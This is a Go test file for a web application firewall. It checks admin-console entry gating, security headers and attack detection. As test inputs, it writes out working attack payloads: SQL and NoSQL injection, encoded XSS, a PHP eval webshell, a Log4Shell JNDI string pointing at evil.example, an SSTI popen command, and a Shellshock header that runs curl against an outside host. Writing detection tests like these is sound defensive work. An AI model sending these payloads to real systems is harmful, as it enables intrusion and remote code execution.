	if err := os.WriteFile(filepath.Join(webDir, "index.html"), []byte("cheesewaf-login"), 0o644); err != nil {
		t.Fatalf("write index: %v", err)
	}
	t.Setenv("CHEESEWAF_WEB_DIR", webDir)

	cfg := config.Default()
	cfg.Console.Login.SecurityEntry.Enabled = true
	cfg.Console.Login.SecurityEntry.Path = "/secure-admin"
	cfg.Console.Login.SecurityEntry.CookieName = "cw_entry_test"
	cfg.Monitor.Prometheus.Enabled = true
	cfg.Monitor.Prometheus.Path = "/metrics"
	cfg.Monitor.Prometheus.Public = false

	var apiHits int
	handler := adminHandler(&cfg, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		apiHits++
		_, _ = w.Write([]byte("api:" + r.URL.Path))
	}), "security-entry-secret")

	const wantBody = `{"error":{"code":"FORBIDDEN","message":"admin entry required"}}`
	assertAPIForbidden := func(t *testing.T, path string) {
		t.Helper()
		rr := httptest.NewRecorder()
		handler.ServeHTTP(rr, httptest.NewRequest(http.MethodGet, path, nil))
		if rr.Code != http.StatusForbidden {
			t.Fatalf("%s: expected 403, got %d: %s", path, rr.Code, rr.Body.String())
		}
		if ct := rr.Header().Get("Content-Type"); !strings.HasPrefix(ct, "application/json") {
			t.Fatalf("%s: expected JSON content-type, got %q", path, ct)
		}
		if rr.Body.String() != wantBody {
			t.Fatalf("%s: body = %q, want %q", path, rr.Body.String(), wantBody)
		}
		if strings.Contains(rr.Body.String(), "teapot") || strings.Contains(rr.Body.String(), "cheesewaf-login") {
			t.Fatalf("%s: API denial must not return HTML/SPA, got %q", path, rr.Body.String())
		}
	}

	assertAPIForbidden(t, "/api/v1/status")
	assertAPIForbidden(t, "/api/auth/login")
	assertAPIForbidden(t, "/metrics") // private metrics require entry cookie
	if apiHits != 0 {
		t.Fatalf("API handler must not run without entry cookie, hits=%d", apiHits)
	}

	// Console paths still get teapot HTML, never JSON.
	console := httptest.NewRecorder()
	handler.ServeHTTP(console, httptest.NewRequest(http.MethodGet, "/login", nil))
	if console.Code != http.StatusTeapot || !strings.Contains(console.Body.String(), "418 I'm a teapot") {
		t.Fatalf("expected console teapot HTML, got %d: %s", console.Code, console.Body.String())
	}

	// Health and public metrics stay open without the entry cookie.
	health := httptest.NewRecorder()
	handler.ServeHTTP(health, httptest.NewRequest(http.MethodGet, "/health", nil))
	if health.Code != http.StatusOK || health.Body.String() != "api:/health" {
		t.Fatalf("expected open /health, got %d: %s", health.Code, health.Body.String())
	}

	cfg.Monitor.Prometheus.Public = true
	publicHandler := adminHandler(&cfg, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte("api:" + r.URL.Path))
	}), "security-entry-secret")
	publicMetrics := httptest.NewRecorder()
	publicHandler.ServeHTTP(publicMetrics, httptest.NewRequest(http.MethodGet, "/metrics", nil))
	if publicMetrics.Code != http.StatusOK || publicMetrics.Body.String() != "api:/metrics" {
		t.Fatalf("expected open public /metrics, got %d: %s", publicMetrics.Code, publicMetrics.Body.String())
	}

	// Correct entry path remains entry (cookie + redirect), never API JSON.
	entry := httptest.NewRecorder()
	handler.ServeHTTP(entry, httptest.NewRequest(http.MethodGet, "/secure-admin", nil))
	if entry.Code != http.StatusFound {
		t.Fatalf("expected entry redirect, got %d: %s", entry.Code, entry.Body.String())
	}
	if loc := entry.Header().Get("Location"); loc != "/login" {
		t.Fatalf("entry Location = %q, want /login", loc)
	}
	cookies := entry.Result().Cookies()
	if len(cookies) != 1 || cookies[0].Name != "cw_entry_test" {
		t.Fatalf("expected entry cookie, got %+v", cookies)
	}

	// With a valid entry cookie, API routes through to the handler.
	apiReq := httptest.NewRequest(http.MethodGet, "/api/v1/status", nil)
	apiReq.AddCookie(cookies[0])
	allowed := httptest.NewRecorder()
	handler.ServeHTTP(allowed, apiReq)
	if allowed.Code != http.StatusOK || allowed.Body.String() != "api:/api/v1/status" {
		t.Fatalf("expected API with entry cookie, got %d: %s", allowed.Code, allowed.Body.String())
	}

	// Entry path configured under /api/* must still mint cookie + redirect, not JSON 403.
	cfg.Console.Login.SecurityEntry.Path = "/api/hidden-entry"
	apiEntryHandler := adminHandler(&cfg, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write([]byte("api:" + r.URL.Path))
	}), "security-entry-secret")
	apiEntry := httptest.NewRecorder()
	apiEntryHandler.ServeHTTP(apiEntry, httptest.NewRequest(http.MethodGet, "/api/hidden-entry", nil))
	if apiEntry.Code != http.StatusFound {
		t.Fatalf("entry under /api must redirect, got %d: %s", apiEntry.Code, apiEntry.Body.String())
	}
	if apiEntry.Header().Get("Location") != "/login" {
		t.Fatalf("entry under /api Location = %q, want /login", apiEntry.Header().Get("Location"))
	}
	if strings.Contains(apiEntry.Body.String(), "admin entry required") {
		t.Fatalf("entry path must never be treated as API denial: %s", apiEntry.Body.String())
	}

	// Non-GET on entry path is teapot, not API JSON.
	badMethod := httptest.NewRecorder()
	apiEntryHandler.ServeHTTP(badMethod, httptest.NewRequest(http.MethodPost, "/api/hidden-entry", nil))
	if badMethod.Code != http.StatusTeapot {
		t.Fatalf("expected non-GET entry to teapot, got %d: %s", badMethod.Code, badMethod.Body.String())
	}
}

func TestAdminHandlerSecurityEntryAPIForbiddenWhenSecretMissing(t *testing.T) {
	webDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(webDir, "index.html"), []byte("cheesewaf-login"), 0o644); err != nil {
		t.Fatalf("write index: %v", err)
	}
	t.Setenv("CHEESEWAF_WEB_DIR", webDir)

	cfg := config.Default()
	cfg.Console.Login.SecurityEntry.Enabled = true
	cfg.Console.Login.SecurityEntry.Path = "/secure-admin"
	cfg.Protection.Bot.Secret = "" // no fallback binding secret
	// Empty auth secret + weak/empty bot secret → fail closed.
	handler := adminHandler(&cfg, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		t.Fatal("API handler must not run when entry secret is missing")
	}), "")

	api := httptest.NewRecorder()
	handler.ServeHTTP(api, httptest.NewRequest(http.MethodGet, "/api/v1/status", nil))
	if api.Code != http.StatusForbidden {
		t.Fatalf("expected JSON 403 without secret, got %d: %s", api.Code, api.Body.String())
	}
	if !strings.Contains(api.Body.String(), `"code":"FORBIDDEN"`) || !strings.Contains(api.Body.String(), "admin entry required") {
		t.Fatalf("unexpected API body: %s", api.Body.String())
	}
	if ct := api.Header().Get("Content-Type"); !strings.HasPrefix(ct, "application/json") {
		t.Fatalf("expected JSON content-type, got %q", ct)
	}

	ui := httptest.NewRecorder()
	handler.ServeHTTP(ui, httptest.NewRequest(http.MethodGet, "/login", nil))
	if ui.Code != http.StatusTeapot {
		t.Fatalf("expected console teapot without secret, got %d: %s", ui.Code, ui.Body.String())
	}
}

func TestAdminHandlerCachesAndCompressesStaticAssets(t *testing.T) {
	webDir := t.TempDir()
	assets := filepath.Join(webDir, "assets")
	if err := os.MkdirAll(assets, 0o755); err != nil {
		t.Fatalf("mkdir assets: %v", err)
	}
	if err := os.WriteFile(filepath.Join(webDir, "index.html"), []byte(strings.Repeat("index", 100)), 0o644); err != nil {
		t.Fatalf("write index: %v", err)
	}
	if err := os.WriteFile(filepath.Join(assets, "app.js"), []byte(strings.Repeat("console.log('cw');", 80)), 0o644); err != nil {
		t.Fatalf("write asset: %v", err)
	}
	t.Setenv("CHEESEWAF_WEB_DIR", webDir)
	handler := adminHandler(&config.Config{}, http.NotFoundHandler(), "cache-secret")

	req := httptest.NewRequest(http.MethodGet, "/assets/app.js", nil)
	req.Header.Set("Accept-Encoding", "gzip")
	rr := httptest.NewRecorder()
	handler.ServeHTTP(rr, req)
	if rr.Code != http.StatusOK {
		t.Fatalf("expected asset 200, got %d", rr.Code)
	}
	if got := rr.Header().Get("Cache-Control"); got != "public, max-age=31536000, immutable" {
		t.Fatalf("unexpected asset cache header %q", got)
	}
	if got := rr.Header().Get("Content-Encoding"); got != "gzip" {
		t.Fatalf("expected gzip asset, got %q", got)
	}
	if got := rr.Header().Get("Content-Type"); !strings.Contains(got, "javascript") {
		t.Fatalf("expected JavaScript content type, got %q", got)
	}

	index := httptest.NewRecorder()
	handler.ServeHTTP(index, httptest.NewRequest(http.MethodGet, "/login", nil))
	if got := index.Header().Get("Cache-Control"); got != "no-cache" {
		t.Fatalf("unexpected index cache header %q", got)
	}
}

func TestAdminStaticContentTypeHasDeterministicFallbacks(t *testing.T) {
	for _, tc := range []struct {
		name string
		want string
	}{
		{name: "app.js", want: "javascript"},
		{name: "app.css", want: "text/css"},
		{name: "manifest.webmanifest", want: "manifest+json"},
	} {
		if got := adminStaticContentType(tc.name); !strings.Contains(got, tc.want) {
			t.Fatalf("%s: content type = %q, want %q", tc.name, got, tc.want)
		}
	}
}

func assertAdminSecurityHeaders(t *testing.T, rr *httptest.ResponseRecorder, wantHSTS bool) {
	t.Helper()
	for name, want := range map[string]string{
		"Cross-Origin-Opener-Policy":   "same-origin",
		"Cross-Origin-Resource-Policy": "same-origin",
		"X-Frame-Options":              "DENY",
		"X-Content-Type-Options":       "nosniff",
		"Referrer-Policy":              "no-referrer",
		"Permissions-Policy":           "camera=(), microphone=(), geolocation=(), payment=()",
	} {
		if got := rr.Header().Get(name); got != want {
			t.Fatalf("header %s = %q, want %q", name, got, want)
		}
	}
	csp := rr.Header().Get("Content-Security-Policy")
	for _, want := range []string{
		"default-src 'self'",
		"script-src 'self'",
		"style-src 'self' 'unsafe-inline'",
		"object-src 'none'",
		"frame-ancestors 'none'",
		"connect-src 'self' ws: wss:",
	} {
		if !strings.Contains(csp, want) {
			t.Fatalf("Content-Security-Policy %q does not contain %q", csp, want)
		}
	}
	hsts := rr.Header().Get("Strict-Transport-Security")
	if wantHSTS && hsts == "" {
		t.Fatal("expected HSTS on HTTPS admin response")
	}
	if !wantHSTS && hsts != "" {
		t.Fatalf("did not expect HSTS on HTTP admin response, got %q", hsts)
	}
}

func TestBuildPipelineUsesSingleSemanticAnalyzerPath(t *testing.T) {
	cfg := &config.Config{
		Sites: []config.SiteConfig{
			{
				ID:      "default",
				Enabled: true,
				WAF: config.WAFConfig{
					Enabled:       true,
					Mode:          "block",
					ParanoiaLevel: 3,
					SemanticEngines: config.SemanticEngineSwitches{
						// This test verifies the SQL path and the shared analyzer
						// identity. Keeping unrelated engines disabled makes the
						// assertion deterministic under macOS -race's 100ms budget.
						SQL: true,
					},
				},
			},
		},
	}
	pipeline, err := buildPipeline(cfg)
	if err != nil {
		t.Fatal(err)
	}
	// SQLi should be detected by Analyzer, not a standalone detector id.
	req, _ := http.NewRequest(http.MethodGet, "/search?q=1%20union%20select%20password%20from%20users", nil)
	reqCtx, err := engine.NewRequestContext(req, "default")
	if err != nil {
		t.Fatal(err)
	}
	result, err := pipeline.Detect(context.Background(), reqCtx)
	if err != nil {
		t.Fatal(err)
	}
	if result == nil || !result.Detected || result.Category != "sqli" {
		t.Fatalf("expected analyzer sqli detection, got %+v", result)
	}
	if !strings.HasPrefix(result.DetectorID, "semantic.analyzer") {
		t.Fatalf("expected single analyzer detector id, got %q", result.DetectorID)
	}
}

func TestBuildPipelineHonorsConfiguredDecodeDepth(t *testing.T) {
	payload := "<script>alert(1)</script>"
	for range 7 {
		payload = url.QueryEscape(payload)
	}

	for _, tc := range []struct {
		name         string
		depth        int
		wantDetected bool
	}{
		{name: "depth six", depth: 6},
		{name: "depth eight", depth: 8, wantDetected: true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			cfg := &config.Config{Sites: []config.SiteConfig{{
				ID:      "default",
				Enabled: true,
				WAF: config.WAFConfig{
					Enabled:       true,
					Mode:          "block",
					ParanoiaLevel: 5,
					SemanticEngines: config.SemanticEngineSwitches{
						XSS: true,
					},
					SemanticPolicy: config.SemanticPolicyConfig{DecodeDepth: tc.depth},
				},
			}}}
			pipeline, err := buildPipeline(cfg)
			if err != nil {
				t.Fatal(err)
			}
			req, _ := http.NewRequest(http.MethodGet, "/search?q="+url.QueryEscape(payload), nil)
			reqCtx, err := engine.NewRequestContext(req, "default")
			if err != nil {
				t.Fatal(err)
			}
			result, err := pipeline.Detect(context.Background(), reqCtx)
			if err != nil {
				t.Fatal(err)
			}
			if got := result != nil && result.Detected; got != tc.wantDetected {
				t.Fatalf("depth %d detected=%v, want %v; result=%+v", tc.depth, got, tc.wantDetected, result)
			}
		})
	}
}

func TestBuildPipelineWiresRCEUmbrellaCategories(t *testing.T) {
	cfg := &config.Config{
		Sites: []config.SiteConfig{
			{
				ID:      "default",
				Enabled: true,
				WAF: config.WAFConfig{
					Enabled:       true,
					Mode:          "block",
					ParanoiaLevel: 3,
					SemanticEngines: config.SemanticEngineSwitches{
						RCE: true,
					},
				},
			},
		},
	}
	pipeline, err := buildPipeline(cfg)
	if err != nil {
		t.Fatal(err)
	}

	tests := []struct {
		name       string
		target     string
		category   string
		detectorID string
	}{
		{name: "webshell", target: "/upload?payload=%3C%3Fphp%20eval(%24_POST%5B%27cmd%27%5D)%3B%20%3F%3E", category: "webshell", detectorID: "protection.webshell"},
		{name: "log4shell", target: "/lookup?value=%24%7Bjndi%3Aldap%3A%2F%2Fevil.example%2Fa%7D", category: "log4shell"},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			req, err := http.NewRequest(http.MethodGet, tc.target, nil)
			if err != nil {
				t.Fatal(err)
			}
			reqCtx, err := engine.NewRequestContext(req, "default")
			if err != nil {
				t.Fatal(err)
			}
			result, err := pipeline.Detect(context.Background(), reqCtx)
			if err != nil {
				t.Fatal(err)
			}
			if result == nil || result.Category != tc.category || result.Action != engine.ActionBlock {
				t.Fatalf("expected production %s detection, got %+v", tc.category, result)
			}
			if tc.detectorID != "" && result.DetectorID != tc.detectorID {
				t.Fatalf("expected detector %q, got %+v", tc.detectorID, result)
			}
		})
	}
}

func TestBuildPipelineBlocksHighConfidenceCVEProbeWithoutSemanticSwitch(t *testing.T) {
	cfg := &config.Config{Sites: []config.SiteConfig{{
		ID: "default", Enabled: true,
		WAF: config.WAFConfig{Enabled: true, Mode: "block", ParanoiaLevel: 3},
	}}}
	pipeline, err := buildPipeline(cfg)
	if err != nil {
		t.Fatal(err)
	}
	request, err := http.NewRequest(http.MethodGet, "/lookup?value=%24%7Bjndi%3Aldap%3A%2F%2Fevil.example%2Fa%7D", nil)
	if err != nil {
		t.Fatal(err)
	}
	requestContext, err := engine.NewRequestContext(request, "default")
	if err != nil {
		t.Fatal(err)
	}
	result, err := pipeline.Detect(context.Background(), requestContext)
	if err != nil {
		t.Fatal(err)
	}
	if result == nil || result.Action != engine.ActionBlock || result.DetectorID != "protection.attackguard.log4shell-jndi" {
		t.Fatalf("CVE guard did not block the Log4Shell probe: %+v", result)
	}
	if !strings.Contains(result.Message, "CVE-2021-44228") {
		t.Fatalf("CVE identifier missing from the audit reason: %+v", result)
	}
}

func TestProbeGuardReloadAtProxyBoundary(t *testing.T) {
	origin := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("X-From-Origin", "yes")
		w.WriteHeader(http.StatusNoContent)
	}))
	defer origin.Close()
	cfg := config.Default()
	cfg.Edge.Cache.Enabled = false
	cfg.Protection.Policy.BotCC = config.ProtectionLevelOff
	cfg.Protection.RateLimit.Enabled = false
	cfg.Protection.IP.Whitelist = nil
	cfg.Protection.IP.Blacklist = nil
	cfg.Sites[0].Upstreams = []config.UpstreamConfig{{Address: origin.URL}}
	cfg.Sites[0].WAF.Mode = "block"
	cfg.Sites[0].WAF.ParanoiaLevel = 3
	cfg.Sites[0].WAF.SemanticEngines = config.SemanticEngineSwitches{}
	p, err := buildPipeline(&cfg)
	if err != nil {
		t.Fatal(err)
	}
	srv, err := proxy.NewServer(&cfg, p, discardDeliveryLogs{})
	if err != nil {
		t.Fatal(err)
	}
	defer srv.Close()
	for _, tc := range []struct {
		guard  string
		header bool
		status int
	}{
		{"inherit", false, http.StatusNoContent},
		{"inherit", true, http.StatusForbidden},
		{"monitor", true, http.StatusNoContent},
		{"off", true, http.StatusNoContent},
		{"inherit", true, http.StatusForbidden},
	} {
		next := cfg
		next.Sites = append([]config.SiteConfig(nil), cfg.Sites...)
		next.Sites[0].WAF.AttackGuard = tc.guard
		p, err = buildPipeline(&next)
		if err != nil {
			t.Fatal(err)
		}
		if err = srv.UpdateSitesAndPipeline(next.Sites, p); err != nil {
			t.Fatal(err)
		}
		req := httptest.NewRequest(http.MethodGet, "http://localhost/index.html", nil)
		if tc.header {
			req.Header.Set("X-Middleware-Subrequest", "fixture")
		}
		rec := httptest.NewRecorder()
		srv.Handler().ServeHTTP(rec, req)
		if rec.Code != tc.status || (rec.Header().Get("X-From-Origin") == "yes") != (tc.status == http.StatusNoContent) {
			t.Fatalf("mode=%q header=%t: status=%d, origin=%q, want status=%d", tc.guard, tc.header, rec.Code, rec.Header().Get("X-From-Origin"), tc.status)
		}
	}
}

func TestBuildPipelineScopesProbeGuardIndependently(t *testing.T) {
	cfg := &config.Config{}
	for _, tc := range []struct {
		id, mode, guard string
		level           int
	}{
		{"inherit", "block", "", 3}, {"explicit", "block", "inherit", 3}, {"disabled", "block", "off", 3}, {"observe", "block", "monitor", 3}, {"site-monitor", "monitor", "inherit", 3}, {"level-zero", "block", "", 0}, {"site-off", "off", "", 3},
	} {
		cfg.Sites = append(cfg.Sites, config.SiteConfig{ID: tc.id, Enabled: true, WAF: config.WAFConfig{
			Enabled: true, Mode: tc.mode, AttackGuard: tc.guard, ParanoiaLevel: tc.level,
			SemanticEngines: config.SemanticEngineSwitches{SQL: true, RCE: true, LFI: true, SSRF: true},
		}})
	}
	pipe, err := buildPipeline(cfg)
	if err != nil {
		t.Fatal(err)
	}
	for id, want := range map[string]engine.Action{
		"inherit": engine.ActionBlock, "explicit": engine.ActionBlock, "disabled": engine.ActionPass,
		"observe": engine.ActionLog, "site-monitor": engine.ActionLog, "level-zero": engine.ActionLog,
		"site-off": engine.ActionPass, "unknown-site": engine.ActionPass,
	} {
		t.Run(id, func(t *testing.T) {
			req, err := http.NewRequest(http.MethodGet, "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", nil)
			if err != nil {
				t.Fatal(err)
			}
			rc, err := engine.NewRequestContext(req, id)
			if err != nil {
				t.Fatal(err)
			}
			hit, err := pipe.Detect(t.Context(), rc)
			if err != nil || hit == nil || hit.Action != want {
				t.Fatalf("action=%v, want %v (hit=%+v, err=%v)", id, want, hit, err)
			}
			if want != engine.ActionPass && (hit.DetectorID != "protection.attackguard.phpunit-eval-stdin" || !strings.Contains(hit.Message, "CVE-2017-9841")) {
				t.Fatalf("probe guard must remain active with semantic engines enabled: %+v", hit)
			}
		})
	}
}

// The analyzer's webshell category was never mounted, so `webshell: true` had
// no production effect: the payload below only reached the separate
// protection.webshell detector mounted under the RCE umbrella. With RCE off,
// detection must come from the semantic analyzer itself.
func TestBuildPipelineWiresWebshellSemanticCategory(t *testing.T) {
	const payload = `<?php eval($_POST['cmd']); ?>`
	buildFor := func(enabled bool) *engine.Pipeline {
		t.Helper()
		cfg := &config.Config{Sites: []config.SiteConfig{{
			ID:      "default",
			Enabled: true,
			WAF: config.WAFConfig{
				Enabled:         true,
				Mode:            "block",
				ParanoiaLevel:   3,
				SemanticEngines: config.SemanticEngineSwitches{Webshell: enabled},
			},
		}}}
		pipeline, err := buildPipeline(cfg)
		if err != nil {
			t.Fatal(err)
		}
		return pipeline
	}
	detect := func(pipeline *engine.Pipeline) *engine.DetectionResult {
		t.Helper()
		req, err := http.NewRequest(http.MethodPost, "/upload.php", bytes.NewBufferString(payload))
		if err != nil {
			t.Fatal(err)
		}
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		reqCtx, err := engine.NewRequestContext(req, "default")
		if err != nil {
			t.Fatal(err)
		}
		result, err := pipeline.Detect(context.Background(), reqCtx)
		if err != nil {
			t.Fatal(err)
		}
		return result
	}

	result := detect(buildFor(true))
	if result == nil || !result.Detected || result.Category != "webshell" {
		t.Fatalf("webshell payload was not detected by the semantic analyzer: %+v", result)
	}
	if result.DetectorID != "semantic.analyzer.webshell" {
		t.Fatalf("expected semantic analyzer webshell detector, got %q", result.DetectorID)
	}

	if disabled := detect(buildFor(false)); disabled != nil && disabled.Detected {
		t.Fatalf("webshell switch off still detected: %+v", disabled)
	}
}

// The analyzer emits shellshock hits from the log4shell detector but the
// category was missing from DetectionCategories, so a runtime hit landed outside
// the reporting set and per-category statistics drifted from detection.
func TestBuildPipelineKeepsShellshockHitInsideReportedCategories(t *testing.T) {
	cfg := &config.Config{Sites: []config.SiteConfig{{
		ID:      "default",
		Enabled: true,
		WAF: config.WAFConfig{
			Enabled:         true,
			Mode:            "block",
			ParanoiaLevel:   3,
			SemanticEngines: config.SemanticEngineSwitches{RCE: true},
		},
	}}}
	pipeline, err := buildPipeline(cfg)
	if err != nil {
		t.Fatal(err)
	}
	req, err := http.NewRequest(http.MethodGet, "/cgi-bin/status", nil)
	if err != nil {
		t.Fatal(err)
	}
	req.Header.Set("User-Agent", `() { :;}; /bin/bash -c "curl http://203.0.113.5/x"`)
	reqCtx, err := engine.NewRequestContext(req, "default")
	if err != nil {
		t.Fatal(err)
	}
	result, err := pipeline.Detect(context.Background(), reqCtx)
	if err != nil {
		t.Fatal(err)
	}
	if result == nil || !result.Detected || result.Category != "shellshock" {
		t.Fatalf("expected shellshock detection, got %+v", result)
	}
	reported := false
	for _, category := range security.DetectionCategories {
		if category == result.Category {
			reported = true
			break
		}
	}
	if !reported {
		t.Fatalf("runtime category %q is missing from DetectionCategories: %v", result.Category, security.DetectionCategories)
	}
}

func TestBuildPipelineHonorsNoSQLSemanticSwitch(t *testing.T) {
	cfg := &config.Config{
		Sites: []config.SiteConfig{
			{
				ID:      "default",
				Enabled: true,
				WAF: config.WAFConfig{
					Enabled:       true,
					Mode:          "block",
					ParanoiaLevel: 3,
					SemanticEngines: config.SemanticEngineSwitches{
						NoSQL: true,
					},
				},
			},
		},
	}
	pipeline, err := buildPipeline(cfg)
	if err != nil {
		t.Fatal(err)
	}
	req, _ := http.NewRequest(http.MethodPost, "/login", bytes.NewBufferString(`{"username":{"$ne":null},"password":{"$ne":null}}`))
	req.Header.Set("Content-Type", "application/json")
	reqCtx, err := engine.NewRequestContext(req, "default")
	if err != nil {
		t.Fatal(err)
	}
	result, err := pipeline.Detect(context.Background(), reqCtx)
	if err != nil {
		t.Fatal(err)
	}
	if result == nil || !result.Detected || result.Category != "nosqli" {
		t.Fatalf("expected NoSQLi detection from site semantic switch, got %+v", result)
	}
}

func TestBuildPipelineHonorsSSTISemanticSwitch(t *testing.T) {
	cfg := &config.Config{
		Sites: []config.SiteConfig{
			{
				ID:      "default",
				Enabled: true,
				WAF: config.WAFConfig{
					Enabled:       true,
					Mode:          "block",
					ParanoiaLevel: 3,
					SemanticEngines: config.SemanticEngineSwitches{
						SSTI: true,
					},
				},
			},
		},
	}
	pipeline, err := buildPipeline(cfg)
	if err != nil {
		t.Fatal(err)
	}
	req, _ := http.NewRequest(http.MethodPost, "/profile", bytes.NewBufferString(`display_name={{config.__class__.__init__.__globals__['os'].popen('id').read()}}`))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	reqCtx, err := engine.NewRequestContext(req, "default")
	if err != nil {
		t.Fatal(err)
	}
	result, err := pipeline.Detect(context.Background(), reqCtx)
	if err != nil {
		t.Fatal(err)
	}
	if result == nil || !result.Detected || result.Category != "ssti" {
		t.Fatalf("expected SSTI detection from site semantic switch, got %+v", result)
	}
}

func TestBuildPipelineScopesSemanticSwitchesPerSite(t *testing.T) {
	cfg := &config.Config{
		Sites: []config.SiteConfig{
			{
				ID:      "site-a",
				Enabled: true,
				WAF: config.WAFConfig{
					Enabled:       true,
					Mode:          "block",
					ParanoiaLevel: 3,
					SemanticEngines: config.SemanticEngineSwitches{
						SQL: true,
					},
				},
			},
			{
				ID:      "site-b",
				Enabled: true,
				WAF: config.WAFConfig{
					Enabled:       true,
					Mode:          "block",
					ParanoiaLevel: 3,
					SemanticEngines: config.SemanticEngineSwitches{
						NoSQL: true,
					},
				},
			},
		},
	}
	pipeline, err := buildPipeline(cfg)
	if err != nil {
		t.Fatal(err)
	}
	body := `{"username":{"$ne":null},"password":{"$ne":null}}`
	reqA, _ := http.NewRequest(http.MethodPost, "/login", bytes.NewBufferString(body))
	reqA.Header.Set("Content-Type", "application/json")
	ctxA, err := engine.NewRequestContext(reqA, "site-a")
	if err != nil {
		t.Fatal(err)
	}
	resultA, err := pipeline.Detect(context.Background(), ctxA)
	if err != nil {
		t.Fatal(err)
	}
	if resultA != nil && resultA.Detected {
		t.Fatalf("expected site-a NoSQL switch to remain disabled, got %+v", resultA)
	}

	reqB, _ := http.NewRequest(http.MethodPost, "/login", bytes.NewBufferString(body))
	reqB.Header.Set("Content-Type", "application/json")
	ctxB, err := engine.NewRequestContext(reqB, "site-b")
	if err != nil {
		t.Fatal(err)
	}
	resultB, err := pipeline.Detect(context.Background(), ctxB)
	if err != nil {
		t.Fatal(err)
	}
	if resultB == nil || !resultB.Detected || resultB.Category != "nosqli" {
		t.Fatalf("expected site-b NoSQLi detection, got %+v", resultB)
	}
}

func TestBuildPipelineScopesCustomRulesPerSite(t *testing.T) {
	cfg := &config.Config{
		Sites: []config.SiteConfig{
			{
				ID:      "site-a",
				Enabled: true,
				WAF: config.WAFConfig{
					Enabled: true,
					Mode:    "block",
				},
			},
			{
				ID:      "site-b",
				Enabled: true,
				WAF: config.WAFConfig{
					Enabled: true,
					Mode:    "block",
					CustomRules: []config.CustomRuleConfig{
						{
							ID:       "block-admin-probe",
							Name:     "Block admin probe",
							Pattern:  `admin_probe_token`,
							Location: "uri",
							Action:   "block",
							Severity: "high",
							Enabled:  true,
						},
					},
				},
			},
		},
	}
	pipeline, err := buildPipeline(cfg)
	if err != nil {
		t.Fatal(err)
	}
	reqA, _ := http.NewRequest(http.MethodGet, "/admin_probe_token", nil)
	ctxA, err := engine.NewRequestContext(reqA, "site-a")
	if err != nil {
		t.Fatal(err)
	}
	resultA, err := pipeline.Detect(context.Background(), ctxA)
	if err != nil {
		t.Fatal(err)
	}
	if resultA != nil && resultA.Detected {
		t.Fatalf("expected site-a custom rule isolation, got %+v", resultA)
	}

	reqB, _ := http.NewRequest(http.MethodGet, "/admin_probe_token", nil)
	ctxB, err := engine.NewRequestContext(reqB, "site-b")
	if err != nil {
		t.Fatal(err)
	}
	resultB, err := pipeline.Detect(context.Background(), ctxB)
	if err != nil {
		t.Fatal(err)
	}
	if resultB == nil || !resultB.Detected || resultB.Category != "custom_rule" {
		t.Fatalf("expected site-b custom rule detection, got %+v", resultB)
	}
}
